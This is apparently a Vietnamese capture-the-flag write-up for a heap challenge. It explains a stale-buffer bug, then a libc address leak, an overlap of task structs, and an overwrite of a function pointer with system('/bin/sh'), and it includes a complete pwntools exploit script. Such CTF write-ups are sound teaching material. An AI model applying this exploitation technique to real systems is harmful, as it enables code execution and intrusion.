# [CTF] - [pwn3]

> **Meta Info**
> - **Author:** Hoan (KMA)
> - **Difficulty:** Easy


---

## PHẦN 1: PHÂN TÍCH BÀI (Challenge Analysis)

### 1. Thông tin chung & Checksec
- **File nhận được:** `tasks_handler tasks_handler.c `  
- **Kết quả checksec:**
  ```bash
      Arch:     amd64-64-little
      RELRO:    Full RELRO
      Stack:    Canary found
      NX:       NX enabled
      PIE:      PIE enabled

### 2. Phân tích tĩnh :
- Code bài này khá là dài , nhưng phần cốt lõi lại rất ít . Tổng quan cơ chế bài sẽ là ra sẽ nhập tên , tạo xóa sửa các `task` và sau đó dùng `op5` để có thể chạy task đó 
- `struct` của mỗi `task` khá rộng và chứa rất nhiều biến nhưng mà ta đang quan tâm cái `input` 
- Có task `read_file` rất có thể nên bắt đầu từ nó . Vì khi chạy nó khai báo `size` rồi gán con trỏ `t->input` lần đầu , nhưng lần 2 chạy dù nhập `size` khác nó vẫn không `reset` mà vẫn để con trỏ ở địa chỉ cũ .
```
        puts("Size: ");
        scanf("%llu", &t->size);
        if(!t->input)
            t->input = malloc(t->size);
        puts("File name: ");
        nbytes = read(0, t->input, t->size);
``` 
- Khai chạy `gdb` ta có thể thấy ở đó có 1 `chunk heap` đang chứa địa chỉ `main arena` , nếu được khả năng lấy được `libc` 
- Bài này đang có 2 khả năng `1 ` lấy shell , `2 leak flag ` đã được đọc ở `task read_file`


## PHẦN 2: HƯỚNG VÀ CÁCH GIẢI :
---
### 1. Ý tưởng :
- Dùng `gdb` để xem `heap` ta thấy điều này : 
```
0x5eb28ce775c0  0x5420230a230a2e6e      0x0000000000000021      n..#.# T!.......
0x5eb28ce775d0  0x0000750067616c66      0x000075a5cfe03b20      flag.u.. ;...u..
0x5eb28ce775e0  0x0000000000000000      0x0000000000000ea1      ................      
0x5eb28ce775f0  0x000075a5cfe03b20      0x000075a5cfe03b20       ;...u.. ;...u..
```
- Khi chạy `read_file` nó sẽ được tạo phía trên vùng `heap` chứ địa chỉ `libc` 
- Ta có thể `leak` nó bằng cách lần đầu chạy `read_file` để `size` chỉ để ghi chữ `flag` hợp lệ , sau đó chạy lại tăng kích thước lên mức tối đa rồi nhập `flag + null` để cho hợp lệ khi kiểm tra và số `byte` cần sao cho đủ để chạm vừa tới địa chỉ `libc` 
- Ta tận dùng `op2` để có thể in chuỗi cho trong `t->input` nhưng ta chưa thể gọi ngay vì trước đó ta đã nhập `flag + null` rồi , vậy nên chọn `op4` để có thể thay đổi dữ liệu có trong đó . 
```
# tao task 
p.sendlineafter(b'name?\n',b'123')
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'> ',b'1')

# chay read_flie 1 
p.sendlineafter(b'> ',b'5')
p.sendlineafter(b'?\n',b'1')
p.sendline(b'0')
p.sendlineafter(b'Size: \n',b'5')
p.sendlineafter(b'name: \n',b'flag')

# chay read_flie 2 
p.sendlineafter(b'> ',b'5')
p.sendlineafter(b'?\n',b'1')
p.sendline(b'0')
p.sendlineafter(b'Size: \n',b'500')
payload = b'flag' + b'\x00' + b'A' * 27
p.sendafter(b'name: \n',payload)

# edit task 
p.sendlineafter(b'> ',b'3')
p.sendline(b'0')
p.sendafter(b'input\n',b'A' * 0x10)

# leak_libc
p.sendlineafter(b'> ',b'2')
p.sendline(b'0')
p.recvuntil(b'A' * 32)
libc_leak = u64(p.recv(6).ljust(8,b'\x00'))
libc.address = libc_leak - 0x203b20
log.info(f'libc leak : {hex(libc_leak)}')
log.info(f'libc adr : {hex(libc.address)}') 
```
- Nhìn vào `run` ta có thể thấy : 
```
 result = tasks[handlers[i].task_id]->func_ptr(tasks[handlers[i].task_id]);
```
- Hay nói cách khác nếu tôi không nhầm thì nó sẽ gọi 
```
t -> func_ptr(t)`
```
- Mà giá trị đầu tiên của `struct task` là `name` vậy nên khả năng nếu 1 cách thần kì nào đó ta ghi đè địa chỉ của `name = /bin/sh` và địa chỉ `func_ptr` thành `system` rồi chọn chạy khả năng sẽ lấy được `shell` 
- Vậy nên ta sẽ tìm cách `override task` 
- Đầu tiên , tôi để ý khi tạo `task read_file` rồi chạy nó , sau đó tạo 1 task nào đó , địa chỉ của chúng sẽ chồng lên :
```
task0
run_task0 
task1
```
- Vậy nên giờ ta sẽ tạo 1 task bất kì , nhưng trước đó vì đã `override` phần đầu của chunks trong `bins` vậy cần phục hồi nó lại sau đó mới tạo thêm được 
- Sau đó chỉ cần `edit` lại `t-input` sao cho căn chỉnh đúng với các giá trị đã nói ở trên , sau đó `run task` là có thể nổ `shell`
- Vì bài này là chạy trên `local` nên tôi không biết cách khai thác này trên `sever` có đúng không
```
## sua lai header
p.sendlineafter(b'> ',b'3')
p.sendline(b'0')
payload = b'A' * 0x10 +  p64(0) + p64(0xea0)
p.sendafter(b'input\n',payload)

# tao task 1
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'> ',b'1')

# ovr task 1
p.sendlineafter(b'> ',b'3')
p.sendline(b'0')
payload = b'A' * 0x10
payload += p64(0) + p64(0x61) 
payload += b'/bin/sh\x00'
payload = payload.ljust(0x10,b'\x00')
payload = payload.ljust(0x68,b'A')
payload += p64(libc.sym['system'])
p.sendafter(b'input\n',payload)

# get_shell
p.sendlineafter(b'> ',b'5')
p.sendlineafter(b'run?\n',b'1')
p.sendline(b'1')

p.interactive()
```


### 2. Kịch bản khai thác :
```
#!/usr/bin/env python3
from pwn import *

exe = ELF("./tasks_handler", checksec=False)
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
ld = ELF("/lib64/ld-linux-x86-64.so.2")
context.binary = exe

p = process(exe.path)

gdb.attach(p, gdbscript='''
    b *main + 141
    b * Read_File + 437
    c
''')

# tao task 
p.sendlineafter(b'name?\n',b'123')
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'> ',b'1')

# chay read_flie 1 
p.sendlineafter(b'> ',b'5')
p.sendlineafter(b'?\n',b'1')
p.sendline(b'0')
p.sendlineafter(b'Size: \n',b'5')
p.sendlineafter(b'name: \n',b'flag')

# chay read_flie 2 
p.sendlineafter(b'> ',b'5')
p.sendlineafter(b'?\n',b'1')
p.sendline(b'0')
p.sendlineafter(b'Size: \n',b'500')
payload = b'flag' + b'\x00' + b'A' * 27
p.sendafter(b'name: \n',payload)

# edit task 
p.sendlineafter(b'> ',b'3')
p.sendline(b'0')
p.sendafter(b'input\n',b'A' * 0x10)

# leak_libc
p.sendlineafter(b'> ',b'2')
p.sendline(b'0')
p.recvuntil(b'A' * 32)
libc_leak = u64(p.recv(6).ljust(8,b'\x00'))
libc.address = libc_leak - 0x203b20
log.info(f'libc leak : {hex(libc_leak)}')
log.info(f'libc adr : {hex(libc.address)}') 

## sua lai header
p.sendlineafter(b'> ',b'3')
p.sendline(b'0')
payload = b'A' * 0x10 +  p64(0) + p64(0xea0)
p.sendafter(b'input\n',payload)

# tao task 1
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'> ',b'1')

# ovr task 1
p.sendlineafter(b'> ',b'3')
p.sendline(b'0')
payload = b'A' * 0x10
payload += p64(0) + p64(0x61) 
payload += b'/bin/sh\x00'
payload = payload.ljust(0x10,b'\x00')
payload = payload.ljust(0x68,b'A')
payload += p64(libc.sym['system'])
p.sendafter(b'input\n',payload)

# get_shell
p.sendlineafter(b'> ',b'5')
p.sendlineafter(b'run?\n',b'1')
p.sendline(b'1')
```
p.interactive()

